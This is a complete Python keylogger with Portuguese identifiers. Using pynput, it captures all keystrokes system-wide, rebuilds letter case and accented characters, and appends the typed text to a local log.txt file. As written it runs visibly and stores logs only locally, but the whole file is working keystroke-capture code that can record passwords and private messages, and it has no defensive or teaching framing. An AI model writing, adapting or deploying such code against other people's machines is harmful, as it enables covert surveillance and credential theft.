from pathlib import Path
import unicodedata
from pynput import keyboard

LOG_FILE = Path("log.txt")
LIMITE_COLUNAS = 80 

TECLAS_IGNORADAS = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
    keyboard.Key.left,
    keyboard.Key.right,
    keyboard.Key.up,
    keyboard.Key.down,
    keyboard.Key.print_screen,
    keyboard.Key.backspace
}

MAPA_TECLAS_ESPECIAIS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.esc: "[ESC]",
}

ACENTOS_MORTOS = {"´", "`", "^", "~", "¨"}

ACENTO_PARA_COMBINAVEL = {
    "´": "\u0301",
    "`": "\u0300",
    "^": "\u0302",
    "~": "\u0303",
    "¨": "\u0308",
}


class RegistradorTeclado:
    def __init__(self, arquivo_log: Path, limite_colunas: int = 80) -> None:
        self.arquivo_log = arquivo_log
        self.limite_colunas = limite_colunas
        self.acento_pendente: str | None = None
        self.shift_pressionado = False
        self.caps_lock_ativo = False
        self.tamanho_linha_atual = 0

    def _escrever(self, texto: str) -> None:
        if not texto:
            return

        saida: list[str] = []
        for ch in texto:
            if ch == "\n":
                saida.append(ch)
                self.tamanho_linha_atual = 0
                continue

            # Quebra a linha ao atingir o limite (preferencialmente após espaço)
            if self.tamanho_linha_atual >= self.limite_colunas:
                if ch == " ":
                    saida.append("\n")
                    self.tamanho_linha_atual = 0
                    continue
                saida.append("\n")
                self.tamanho_linha_atual = 0

            saida.append(ch)
            self.tamanho_linha_atual += 1

        with self.arquivo_log.open("a", encoding="utf-8") as arquivo:
            arquivo.write("".join(saida))

    def _deve_ser_maiuscula(self) -> bool:
        return self.shift_pressionado ^ self.caps_lock_ativo

    def _aplicar_caixa(self, char: str) -> str:
        if not char.isalpha():
            return char
        return char.upper() if self._deve_ser_maiuscula() else char.lower()

    def _combinar_acento(self, char: str) -> str:
        assert self.acento_pendente is not None
        combinavel = ACENTO_PARA_COMBINAVEL.get(self.acento_pendente)
        acento_anterior = self.acento_pendente
        self.acento_pendente = None

        char_ajustado = self._aplicar_caixa(char)
        if combinavel and char_ajustado.isalpha():
            composto = unicodedata.normalize("NFC", char_ajustado + combinavel)
            if composto != char_ajustado + combinavel:
                return composto

        return acento_anterior + char_ajustado

    def ao_soltar(self, key) -> None:
        if key in (keyboard.Key.shift, keyboard.Key.shift_r):
            self.shift_pressionado = False

    def processar_tecla(self, key) -> None:
        if key in (keyboard.Key.shift, keyboard.Key.shift_r):
            self.shift_pressionado = True
            return

        if key == keyboard.Key.caps_lock:
            self.caps_lock_ativo = not self.caps_lock_ativo
            return

        if key == keyboard.Key.backspace and self.acento_pendente:
            self.acento_pendente = None
            return

        char = getattr(key, "char", None)

        if char:
            if char in ("\n", "\t") or ord(char) >= 32:
                if char in ACENTOS_MORTOS:
                    if self.acento_pendente:
                        self._escrever(self.acento_pendente)
                    self.acento_pendente = char
                    return

                if self.acento_pendente:
                    self._escrever(self._combinar_acento(char))
                else:
                    self._escrever(self._aplicar_caixa(char))
            return

        if key in TECLAS_IGNORADAS:
            return

        if self.acento_pendente:
            self._escrever(self.acento_pendente)
            self.acento_pendente = None

        if key in MAPA_TECLAS_ESPECIAIS:
            self._escrever(MAPA_TECLAS_ESPECIAIS[key])
        else:
            nome = getattr(key, "name", None) or str(key)
            self._escrever(f"[{nome}]")


def main() -> None:
    registrador = RegistradorTeclado(LOG_FILE, limite_colunas=LIMITE_COLUNAS)
    print(f"Escutando teclado... Salvando em '{LOG_FILE.resolve()}'. Pressione Ctrl+C para encerrar.")
    try:
        with keyboard.Listener(
            on_press=registrador.processar_tecla,
            on_release=registrador.ao_soltar,
        ) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\nExecução encerrada pelo usuário.")


if __name__ == "__main__":
    main()